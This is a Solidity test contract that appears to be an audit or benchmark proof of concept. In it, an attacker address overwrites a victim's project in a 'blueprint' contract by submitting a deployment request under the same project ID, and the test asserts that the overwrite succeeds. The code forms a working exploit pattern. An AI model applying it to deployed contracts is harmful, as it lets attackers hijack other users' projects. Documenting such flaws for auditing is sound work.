// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));

        // Victim creates project + proposal request
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "victimProposal", "http://victim");

        // Attacker attempts to overwrite via deployment request on same projectId
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndDeploymentRequest.selector,
                pid, "attackerProposal", "http://attacker"
            )
        );
        assertTrue(ok, "attacker overwrite should succeed");
    }
}
